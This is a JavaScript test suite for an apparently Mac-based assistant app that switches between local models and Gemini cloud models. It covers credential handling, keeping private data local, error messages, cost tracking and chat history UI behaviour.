  state.cloud = ""; state.cloudLast = ""; state.think = 0; cloudEdit = ""; $("cloudbar").hidden = true; MEM.length = 0; saveMem();
  await native("cloudKey", { set: "" }); await native("cloudKey", { profile: "secondary", set: "" });
  cloudKey = false; secondaryCloudKey = false; save(); paint();
};
tt("gemini: key bar, then the model choice (all sizes)", async () => {
  await cloudOff(); await freshAll();
  try {
    for (const [n, w, h, full] of SIZES) {
      await native("cloudKey", { set: "" }); state.cloud = ""; $("cloudbar").hidden = true; await uxSize(w, h || 400, full);
      await pickCloud(); ttOk($("ckey"), "no key field"); ttEq(state.cloud, "", "cloud on without a key"); await uxShot(`gemini-key-${n}`);
      ttOk($("cloudbar").scrollWidth <= $("cloudbar").clientWidth + 1, "key bar overflows " + n);
      $("ckey").value = FKEY; $("cloudbar").querySelector("[data-save]").click();
      await ttUntil(() => state.cloud === "gemini-4-hydrogen", 3000, 50); await uxShot(`gemini-models-${n}`);
      ttOk(["hydrogen-free", "gemini-3.8-flash", "gemma-4-31b"].every(id => $("cloudbar").querySelector(`[data-c="${id}"]`)), "secondary models missing");
      ttOk($("model").getBoundingClientRect().right <= innerWidth, "model switch overflows " + n);
      const c = document.querySelector(".controls"); ttOk(c.scrollWidth <= c.clientWidth + 1, "controls overflow " + n);
    }
    ttNot(JSON.stringify(localStorage), /TESTKEY/, "key in localStorage");
    ttEq(await native("cloudKey"), true); ttNot(document.documentElement.outerHTML, /TESTKEY/, "key left in the page");
  } finally { await cloudOff(); }
});
tt("gemini: model registry binds legacy models to primary and new targets to secondary", async () => {
  await cloudOff(); await freshAll(); await fetch(API + "/__cloudclear", { method: "POST", body: "{}" });
  try {
    await native("cloudKey", { set: FKEY });
    await native("cloudKey", { profile: "secondary", set: SKEY });
    const expected = [
      ["gemini-4-neon", FKEY], ["gemini-4-hydrogen", FKEY],
      ["hydrogen-free", SKEY, "gemini-4-hydrogen"], ["gemini-3.8-flash", SKEY], ["gemma-4-31b", SKEY, "gemma-4-31b-it"],
    ];
    for (const [model, key, api = model] of expected) {
      state.cloud = model; state.auto = false; state.web = 0; save(); paint(); reset(); q.value = "synthetic routing check";
      await fakeLLM({ answer: "OK." }); await send();
      const req = (await cloudSent()).at(-1);
      ttEq([req?.body.model, req?.auth], [api, "Bearer " + key], model + " credential binding");
      ttHas(turns.at(-1)?.answer || "", /OK/, model + " got no answer"); ttEq(turns.at(-1).model, model);
      ttEq(req.body.reasoning_effort, model === "gemma-4-31b" ? undefined : "low", model + " effort");
    }
    ttNot(localStorage.getItem("qc"), /TESTKEY|TESTSECONDARY/, "key persisted in UI state");
    ttNot(document.documentElement.outerHTML, /TESTKEY|TESTSECONDARY/, "key leaked into page");
    ttNot(JSON.stringify(await cloudSent()).replace(/"auth":"Bearer [^"]+"/g, ""), /TESTKEY|TESTSECONDARY/, "key leaked outside authorization header");
  } finally { await fakeLLM({}); await cloudOff(); }
});
tt("gemini: secondary profile can be configured and used without a primary key", async () => {
  await cloudOff(); await freshAll(); await fetch(API + "/__cloudclear", { method: "POST", body: "{}" });
  try {
    await pickCloud();
    ttHas($("cloudbar").textContent, /Google API key · primary/);
    $("cloudbar").querySelector("[data-switch-profile]").click();
    ttHas($("cloudbar").textContent, /Google API key · secondary/);
    $("ckey").value = SKEY; $("cloudbar").querySelector("[data-save]").click();
    await ttUntil(() => state.cloud === "hydrogen-free" && secondaryCloudKey, 3000, 50);
    ttEq(await native("cloudKey"), false, "secondary setup changed primary credential");
    ttEq(await native("cloudKey", { profile: "secondary" }), true);
    $("cloudbar").querySelector('[data-c="gemma-4-31b"]').click();
    reset(); q.value = "secondary-only route"; await fakeLLM({ answer: "OK." }); await send();
    const requests = await cloudSent();
    ttOk(requests.length > 0 && requests.every(r => r.auth === "Bearer " + SKEY), "secondary-only route used another credential");
  } finally { await fakeLLM({}); await cloudOff(); }
});
tt("gemini: secondary auth and quota failures do not fall back or expose provider text", async () => {
  await cloudOff(); await cloudOn(); await fetch(API + "/__cloudclear", { method: "POST", body: "{}" });
  try {
    state.cloud = "gemma-4-31b"; save(); paint(); await native("cloudKey", { profile: "secondary", set: "" });
    q.value = "keep question"; await send();
    ttOk(!$("cloudbar").hidden && $("ckey"), "missing secondary credential did not request its own key");
    ttEq(q.value, "keep question"); ttEq((await cloudSent()).length, 0, "missing secondary key used another route");
    await native("cloudKey", { profile: "secondary", set: SKEY }); secondaryCloudKey = true;
    $("cloudbar").hidden = true; await native("__calls", { clear: true });
    await fakeLLM({ status: 429, error: "quota" }); reset(); q.value = "quota isolation"; await send();
    ttEq((await cloudSent()).map(r => r.auth), ["Bearer " + SKEY], "quota failure retried another credential");
    ttHas(out.textContent, /quota for the secondary API key/);
    ttNot(JSON.stringify(await native("__calls")), /startBackend/, "quota failure restarted the local model server");
    await fakeLLM({ status: 401, error: SKEY }); reset(); q.value = "redaction check"; await send();
    ttNot(out.textContent + localStorage.getItem("qc") + document.documentElement.outerHTML, /TESTSECONDARY/, "provider error exposed the secondary key");
  } finally { await fakeLLM({}); await cloudOff(); }
});
tt("gemini: answer, thinking level, no llama-only fields, memory stays on the Mac", async () => {
  await cloudOn({ think: 3 }); MEM.push({ t: "Numele meu e Zamfir Testescu", at: 1 });
  try {
    await fakeLLM({ answer: "Salut de la Gemini." }); q.value = "cum mă cheamă pe mine?"; await send();
    const t = turns.at(-1), [r] = await cloudSent();
    ttEq(t.model, "gemini-4-neon"); ttHas(t.answer, /Salut de la Gemini/); ttHas(t.meta, /Gemini Neon/);
    ttEq(r.auth, "Bearer " + FKEY); ttEq([r.body.model, r.body.reasoning_effort, r.body.stream], ["gemini-4-neon", "high", true]);
    ttNot(JSON.stringify(r.body), /Testescu|chat_template_kwargs|thinking_budget|complet local/, "wrong fields or memory sent to Google");
    await uxShot("gemini-answer");
  } finally { await cloudOff(); }
});
tt("gemini: memory beside earlier local answers and in searches is not sent", async () => {
  await cloudOn({ cloud: "" }); MEM.push({ t: "Numele meu e Zamfir Testescu", at: 1 });
  try {
    // răspunsul spune ce era în memorie: chatul rămâne local și după ce alegi Gemini
    await fakeLLM({ answer: "Te cheamă Zamfir Testescu.", aux: "vreme" }); q.value = "cum mă cheamă pe mine?"; await send();
    state.cloud = "gemini-4-neon"; q.value = "și mai scurt?"; await send(); ttEq((await cloudSent()).length, 0, "answer built from memory went to Google"); reset();
    await fakeModels({ "qwen-9b": "unloaded", "qwen-27b": "unloaded" });
    state.web = 1; q.value = "cum e vremea azi la mine?"; await send();
    const c = await cloudSent(); ttOk(c.length >= 2, "expected a search helper and an answer, got " + c.length);
    ttNot(JSON.stringify(c), /Testescu/, "memory sent to Google");
  } finally { await fakeModels({ "qwen-9b": "loaded" }); await cloudOff(); }
});
tt("gemini: window text, meetings, saved chats and chats containing them stay local", async () => {
  try {
    await cloudOn(); await fakeLLM({ answer: "Local." });
    ctx.text = "text sintetic din fereastră"; ctx.from = "Mail"; ctx.kind = "win"; q.value = "rezumă"; await send();
    ttOk(MODELS[turns.at(-1).model], "window text went to " + turns.at(-1).model); ttEq(turns.at(-1).priv, true);
    q.value = "și mai scurt?"; await send(); ttOk(MODELS[turns.at(-1).model], "follow-up of a private chat went to Google");
    ttEq((await cloudSent()).length, 0, "requests to Google");
    reset(); q.value = "ce am discutat ieri despre buget?"; await send(); ttEq((await cloudSent()).length, 0, "history question");
    reset(); q.value = "salut"; await send(); ttEq(turns.at(-1).model, "gemini-4-neon", "a clean chat uses Gemini again");
  } finally { await cloudOff(); }
});
tt("gemini: calendar requests stay local; Auto and Redo never use Gemini", async () => {
  try {
    await cloudOn({ cloud: "" }); await fakeLLM({ answer: "Ok." });
    q.value = "scrie un script python"; await send(); ttOk(MODELS[turns.at(-1).model], "auto picked cloud");
    state.cloud = "gemini-4-neon"; await fakeLLM({ answer: "x", aux: "{}" }); reset(); q.value = "pune în calendar dentist mâine la 10"; await send();
    ttEq((await cloudSent()).length, 0, "calendar request sent to Google");
    await fakeLLM({ answer: "Ok." }); reset(); q.value = "salut"; await send(); const n = (await cloudSent()).length; ttEq(n, 1);
    await send(null, null, { redo: turns.at(-1) }); ttEq((await cloudSent()).length, 1, "redo with the local model went to Google");
  } finally { await cloudOff(); }
});
tt("gemini: errors are clear and don't restart the local server", async () => {
  try {
    for (const [status, error, re] of [[429, "quota", /limit/], [400, "API key not valid", /refused the API key/], [503, "overloaded", /overloaded right now \(error 503\)/], [404, "not found", /error 404.*⌘3/]]) {
      await cloudOn(); await native("__calls", { clear: true }); await fakeLLM({ status, error }); q.value = "salut"; await send();
      ttHas(out.textContent, re); ttOk(!(await native("__calls")).some(c => c.cmd === "startBackend"), "startBackend");
    }
    await fakeLLM({ answer: "" }); reset(); q.value = "salut"; await send(); ttHas(out.textContent, /empty answer/);
    await native("cloudKey", { set: "" }); reset(); q.value = "păstrează întrebarea"; await send();
    ttOk($("ckey") && !$("cloudbar").hidden, "no key bar"); ttEq(q.value, "păstrează întrebarea");
  } finally { q.value = ""; await fakeLLM({}); await cloudOff(); }
});
tt("safety: the page can stream only from local servers", async () => {
  let err = ""; try { await streamFetch("https://example.com/x", {}, new AbortController().signal); } catch (e) { err = String(e); }
  ttHas(err, /URL invalid/);
});
tt("gemini: ⌘3 and the button really open the bar (key event, click)", async () => {
  await cloudOff(); await freshAll();
  try {
    const key = () => q.dispatchEvent(new KeyboardEvent("keydown", { key: "3", code: "Digit3", metaKey: true, bubbles: true, cancelable: true }));
    q.focus(); key(); await ttUntil(() => !$("cloudbar").hidden, 1500, 30); ttOk($("ckey") && $("cloudbar").getBoundingClientRect().height > 20, "⌘3 showed nothing");
    $("cloudbar").hidden = true; document.querySelector('#model [data-m="cloud"]').click();
    await ttUntil(() => !$("cloudbar").hidden, 1500, 30); ttOk($("ckey"), "click showed nothing");
  } finally { await cloudOff(); }
});
tt("gemini cost: exact from usage, helpers included, month total, estimates marked, local free", async () => {
  const spent = () => state.cloudSpend?.[monthKey()] || 0, near = (a, b, m) => ttOk(Math.abs(a - b) < 1e-9, `${m}: ${a} vs ${b}`);
  try {
    await cloudOn(); state.cloudSpend = {};
    const usage = { prompt_tokens: 1000, completion_tokens: 200, total_tokens: 1500 };     // 300 = gândire, neinclusă în completion
    await fakeLLM({ answer: "Ok.", usage }); q.value = "salut"; await send();
    near(turns.at(-1).use.usd, (1000 * 3 + 500 * 15) / 1e6, "neon"); ttHas(turns.at(-1).meta, /~\$0\.011$|~\$0\.010$/); ttEq((await cloudSent())[0].body.stream_options, { include_usage: true });
    ttHas(out.querySelector(".turn:last-child .meta span").title, /1,000 tokens in · 500 out/); near(spent(), .0105, "month");
    await uxShot("gemini-cost");
    await fakeModels({ "qwen-9b": "unloaded", "qwen-27b": "unloaded" }); reset(); state.cloud = "gemini-4-hydrogen"; state.web = 1;
    await fakeLLM({ answer: "Ok.", aux: "vreme", usage: { ...usage, prompt_tokens_details: { cached_tokens: 400 } }, aux_usage: { prompt_tokens: 100, total_tokens: 110 } });
    q.value = "cum e vremea azi?"; await send();
    near(turns.at(-1).use.usd, (600 * 1.5 + 400 * .075 + 500 * 7.5 + 100 * 1.5 + 10 * 7.5) / 1e6, "hydrogen + helper");
    state.web = 0; await fakeLLM({ answer: "Ok." }); reset(); q.value = "salut"; await send(); ttOk(turns.at(-1).use.est && turns.at(-1).use.usd > 0); ttHas(turns.at(-1).meta, /≈|</);
    let was = spent(); await fakeLLM({ status: 429, error: "quota" }); reset(); q.value = "salut"; await send(); near(spent(), was, "refused request was charged");
    await fakeLLM({ answer: "lung ".repeat(400), delay_ms: 20 }); reset(); q.value = "salut"; const p = send(); await ttUntil(() => /lung/.test(out.textContent), 5000, 30); ctrl.abort(); await p;
    ttOk(turns.at(-1).use.est, "stopped answer should be marked as estimated"); ttOk(spent() > was);
    await fakeModels({ "qwen-9b": "loaded" }); was = spent(); state.cloud = ""; await fakeLLM({ answer: "Ok.", usage }); reset(); q.value = "salut"; await send();
    ttOk(!turns.at(-1).use); ttNot(turns.at(-1).meta, /\$/); near(spent(), was, "local answer was charged");
    ttEq([usd({ usd: 0 }), usd({ usd: .00001 }), usd({ usd: 1.234 }), usd({ usd: .5, est: true })], ["$0", "<$0.0001", "~$1.23", "≈$0.500"]);
  } finally { state.cloudSpend = {}; await fakeModels({ "qwen-9b": "loaded" }); await fakeLLM({}); await cloudOff(); }
});
tt("history: select several chats, confirm, delete (small and full window)", async () => {
  await freshAll();
  try {
    for (const [n, w, h, full] of SIZES) {
      const ids = [0, 1, 2, 3].map(i => `pick-${n}-${i}`);
      for (const [i, id] of ids.entries()) await native("histSave", { id, data: JSON.stringify({ id, turns: [] }), meta: { title: "Chat de test " + i, updated: Date.now() + i, model: "qwen-9b", n: 1 } });
      await uxSize(w, h || 500, full); if (full) await sideRefresh(); else await openHist();
      $("hbar").querySelector("[data-pick]").click(); const row = i => $("hlist").querySelector(`[data-id="${ids[i]}"]`);
      ttOk($("hbar").querySelector("[data-delsel]").disabled); row(0).click(); row(1).click(); row(2).click(); row(2).click();
      ttHas($("hbar").textContent, /Delete 2 chats/); await uxShot("hist-select-" + n);
      ttOk($("hbar").scrollWidth <= $("hbar").clientWidth + 1, "bar overflows " + n);
      const del = () => $("hbar").querySelector("[data-delsel]"); del().click(); ttHas(del().textContent, /for good\?/); ttEq((await native("histList")).filter(x => ids.includes(x.id)).length, 4, "deleted without confirmation");
      row(3).click(); ttHas(del().textContent, /Delete 3 chats/, "changing the selection must ask again"); row(3).click();
      del().click(); await uxShot("hist-sure-" + n); del().click(); await ttUntil(() => !histPick, 3000, 30);
      ttEq((await native("histList")).filter(x => ids.includes(x.id)).map(x => x.id).sort(), [ids[2], ids[3]]);
      $("hbar").querySelector("[data-pick]").click(); document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true })); ttOk(!histPick, "Esc keeps selecting");
      await native("histDelete", { ids }); if (!full) closeHist();
    }
  } finally { await uxSize(760, 400, false); if (histOpen) closeHist(); }
});

/* ---------- audit dec. 2026: cazuri găsite pe drumuri reale ---------- */
const savedConvs = async () => { const r = []; for (const h of await native("histList")) r.push(JSON.parse(await native("histLoad", { id: h.id }))); return r; };
tt("audit: Stop or an error while Research is planning frees the app and gives the question back", async () => {
  await freshAll(); state.web = 3; await fakeLLM({ answer: "x", hang_ms: 2500 });
  q.value = "istoria cafelei în Europa"; const p = send(); await ttSleep(500); key("Escape", { code: "Escape" }); await p;
  ttOk(!busy, "still busy"); ttEq(q.value, "istoria cafelei în Europa"); ttOk(!out.querySelector(".turn"), "empty turn left"); await ttSleep(2300);
  await fakeLLM({ status: 500, error: "x" }); await send(); ttOk(!busy, "busy after an error"); ttOk(out.querySelector(".retry"), "no Try again"); state.web = 0;
});
tt("audit: photos that arrive late never put the answer in another chat", async () => {
  await freshAll(); state.web = 0; await fakeLLM({ answer: "Prima." }); q.value = "prima întrebare"; await send(); const id1 = convId;
  reset(); await fakeLLM({ answer: "Ada a fost matematiciană." });
  await ttFake("search", [{ title: "a", url: "https://a.example", img: "https://a.example/a.jpg", thumb: PX(40, 30, "#456") }]); state.web = 1;
  await ttFake("__delay_search_images", 900);
  try {
    q.value = "cine e Ada Lovelace"; const p = send(); await ttUntil(() => /matematician/.test(out.textContent), 6000, 20);
    await ttUntil(() => !busy, 600, 20).catch(() => {}); await loadConv(id1); await ttSleep(1200);
  } finally { await ttFake("__delay_search_images", 0); await ttFake("search", []); }
  ttEq(turns.map(t => t.ask), ["prima întrebare"]);
  for (const c of await savedConvs()) if (c.id === id1) ttEq(c.turns.length, 1, "mixed chats");
});
tt("audit: another chat can't be opened over an answer in progress; ⌘N keeps what was written", async () => {
  await freshAll(); state.web = 0; await fakeLLM({ answer: "Prima." }); q.value = "chat vechi audit"; await send(); const id1 = convId; reset();
  await fakeLLM({ answer: LONG_MD, delay_ms: 30, chunk: 10 }); q.value = "chat întrerupt audit"; send(); await ttSleep(900);
  await loadConv(id1); ttOk(busy && convId !== id1, "the answer was dropped");
  key("n", { metaKey: true }); await ttSleep(600); ttEq(turns.length, 0);
  const c = (await savedConvs()).find(c => c.turns[0].ask === "chat întrerupt audit"); ttOk(c, "interrupted chat not saved"); ttOk(c.turns[0].stopped && LONG_MD.startsWith(c.turns[0].answer.slice(0, 40)), "partial answer");
});
tt("audit: Try again after an error sends the attachment again, private kind included", async () => {
  await freshAll(); state.web = 0; await fakeLLM({ status: 500, error: "x" });
  setContext("DOCSINTETIC de probă, factura din mai.", "Mail"); ctx.kind = "win"; q.value = "ce sumă?"; await send();
  await fakeLLM({ answer: "Mai." }); out.querySelector(".retry").click(); await ttUntil(() => turns.at(-1)?.answer === "Mai.", 5000, 50);
  const st = await (await fetch(API + "/__state")).json(); ttHas(JSON.stringify(st.sent.at(-1)), /DOCSINTETIC/); ttOk(turns.at(-1).priv, "private mark lost");
});
tt("audit: private answers don't reach web queries or an online fact-check", async () => {
  await freshAll(); turns.push({ ask: "rezumă", content: "Textul ferestrei x", priv: true, answer: "Factura SECRETSINTETIC 3400 lei", src: [], imgs: [] });
  await fakeLLM({ answer: "ok", aux: "factura" }); await searchQuery("ce trebuie să fac azi?", FAST, new AbortController().signal);
  const st = await (await fetch(API + "/__state")).json(); ttHas(JSON.stringify(st.last), /ce trebuie să fac azi/); ttNot(JSON.stringify(st.last), /SECRETSINTETIC/);
  key("f", { metaKey: true, shiftKey: true }); await ttSleep(300); ttEq(turns.length, 1, "private answer sent to fact-check");
});
tt("audit: short follow-ups keep the system prompt identical", async () => {
  await freshAll(); MEM.length = 0; state.web = 0; const sent = [];
  for (const s of ["Care este capitala Franței?", "da, mai scurt", "more detail please"]) { await fakeLLM({ answer: "Ok." }); q.value = s; await send(); sent.push((await (await fetch(API + "/__state")).json()).sent.at(-1)); }
  ttEq(sent[1][0], sent[0][0]); ttEq(sent[2][0], sent[0][0]); ttEq(sent[2][1], sent[0][1]); ttHas(JSON.stringify(sent[0].at(-1)), /LANGUAGE RULE.*Romanian/);
});
tt("audit: a very long chat is cut rarely, not at every question", async () => {
  await freshAll(); const h = []; let last = null, cuts = 0;
  for (let i = 0; i < 40; i++) { h.push({ content: "q" + i + "x".repeat(2000) }, { content: "a".repeat(2000) }); const k = trimmed(h, 60000); const f = k[0].content.slice(0, 4); ttOk(k.length && k.reduce((n, m) => n + m.content.length, 0) < 60000); if (last && f !== last) cuts++; last = f; }
  ttOk(cuts >= 1 && cuts <= 5, "cuts: " + cuts);
});
tt("audit: opening the window wakes a sleeping model, and on Auto the right one", async () => {
  await freshAll(); state.auto = true; state.cloud = ""; state.model = SMART; const st = async () => (await fetch(API + "/__state")).json();
  await fetch(API + "/__models", { method: "POST", body: JSON.stringify({ [FAST]: "sleeping", [SMART]: "unloaded" }) }); const n = (await st()).requests;
  await warm(); await ttSleep(300); const s = await st(); ttOk(s.requests > n, "nothing was sent to wake it"); ttEq(s.models[SMART], "unloaded", "loaded the large model for nothing");
});
tt("audit: greetings, documents and the web", async () => {
  const s = new AbortController().signal; await fakeLLM({ answer: "NU" });
  for (const t of ["salut ce vreme e azi în Cluj", "hey what's the latest iPhone price", "Highest inflation rate this month 2026"]) ttOk(await autoWeb(t, false, FAST, s) >= 1, t);
  for (const t of ["salut", "bună ziua!", "thanks", "hi"]) ttEq(await autoWeb(t, false, FAST, s), 0, t);
  ttEq(await autoWeb("care e ultima clauză din contract?", true, FAST, s), 0, "searched for something in the document");
});
tt("audit: italics, links with brackets, translations", async () => {
  ttHas(md("_(stopped)_", []), /<em>\(stopped\)<\/em>/); ttNot(md("snake_case_name și _x_y", []), /<em>/);
  ttHas(md("[Java](https://en.wikipedia.org/wiki/Java_(island))", []), /href="https:\/\/en\.wikipedia\.org\/wiki\/Java_\(island\)"/);
  ttHas(langRule("Tradu în engleză: vreau o cafea și un ceai"), /translation/); ttNot(langRule("Tradu în engleză: vreau o cafea"), /whole answer in Romanian/);
});
tt("audit: the window grows to show a whole panel", async () => {
  await freshAll(); await openHist(); ttOk($("histb").classList.contains("on")); await native("full", { on: true }); await ttSleep(300); await native("full", { on: false }); await ttSleep(300);
  ttOk(!$("histb").classList.contains("on"), "History icon left lit"); await uxSize(760, undefined, false);
  for (const [id, open, close] of [["keys", () => toggleKeys(true), () => toggleKeys(false)], ["acts", openActs, closeActs]]) {
    open(); await ttSleep(600); const k = $(id); ttOk(k.clientHeight > 150 && k.scrollHeight - k.clientHeight <= 1, id + ": " + k.clientHeight + " of " + k.scrollHeight + " px"); close(); await ttSleep(200);
  }
});
tt("audit: panels scroll in a short window; Defaults asks first", async () => {
  await freshAll(); openActs(); const n = ACTIONS.length; ACTIONS.push({ name: "A mea", prompt: "x", paste: false }); renderActs();
  const b = () => $("acts").querySelector('[data-op="reset"]'); b().click(); ttEq(ACTIONS.length, n + 1, "erased in one click"); ttHas(b().textContent, /Replace all/); b().click(); ttEq(ACTIONS.at(-1).name === "A mea", false); closeActs();
  $("app").style.maxHeight = "260px"; try { toggleKeys(true); const k = $("keys"); ttOk(k.scrollHeight > k.clientHeight + 20 && getComputedStyle(k).overflowY === "auto" && k.getBoundingClientRect().bottom <= $("app").getBoundingClientRect().bottom + 1, "cut off"); } finally { toggleKeys(false); $("app").style.maxHeight = ""; }
});
tt("gemini: ⌥Space over selected text waits for ↵, local models still answer at once", async () => {
  try {
    await cloudOn(); await fakeLLM({ answer: "Ok." });
    for (const s of ["ce înseamnă sintetic?", "Text sintetic lung. ".repeat(40)]) {
      window.autoAsk(s, "Notes"); await ttSleep(400);
      ttEq((await cloudSent()).length, 0, "sent without ↵"); ttOk(!busy && (q.value + ctx.text).includes(s.trim().slice(0, 15)), "the text is not in the chat");
    }
    await send(); ttEq((await cloudSent()).length, 1);
    state.cloud = ""; window.autoAsk("ce înseamnă sintetic?", "Notes"); await ttUntil(() => turns.length === 1 && !busy, 5000, 50); ttEq((await cloudSent()).length, 1);
  } finally { await cloudOff(); }
});
tt("internet button keeps Photos only and Research on", async () => {
  await freshAll(); const lit = id => $(id).classList.contains("on"), PX1 = "data:image/gif;base64,R0lGODlhAQABAAAAACw=";
  try {
    for (const [btn, mode] of [["pics", 4], ["deep", 3]]) {
      state.web = -1; save(); paint(); $(btn).click(); ttEq(state.web, mode);
      for (const m of [0, 1, 2, -1, 0, 1]) { $("web").click(); ttEq(state.web, mode, btn + " switched off by the internet button"); ttOk(lit(btn)); ttEq(state.webPrev, m); ttEq(lit("web"), m > 0); }
      $(btn).click(); ttEq(state.web, 1, "the internet mode picked meanwhile is used after"); ttOk(!lit(btn) && lit("web"));
    }
    $("pics").click(); $("web").click(); await ttFake("search", [{ title: "a", url: "https://a.example", img: "https://a.example/a.jpg", thumb: PX1 }]);
    q.value = "Lisabona"; await send(); ttOk(turns.at(-1).photos && turns.at(-1).imgs.length === 1, "no gallery"); ttEq(state.web, 4, "still on after a gallery");
    for (const [tag, w, h, full] of [SIZES[0], SIZES[1], SIZES[3]]) {
      await uxSize(w, h || undefined, full); $("web").click(); await ttSleep(300);
      for (const x of document.getAnimations()) try { x.finish(); } catch {}      // fereastra ascunsă îngheață animațiile
      ttOk(getComputedStyle($("pics")).backgroundColor !== "rgba(0, 0, 0, 0)", "Photos only is not lit"); ttOk(!ctxNote || ctxNote.msg === flashMsg, "an old message stays under the new one"); await uxShot("photos-with-internet-" + tag);
    }
    await uxSize(760, undefined, false);
  } finally { await ttFake("search", []); state.web = -1; delete state.webPrev; save(); paint(); }
});
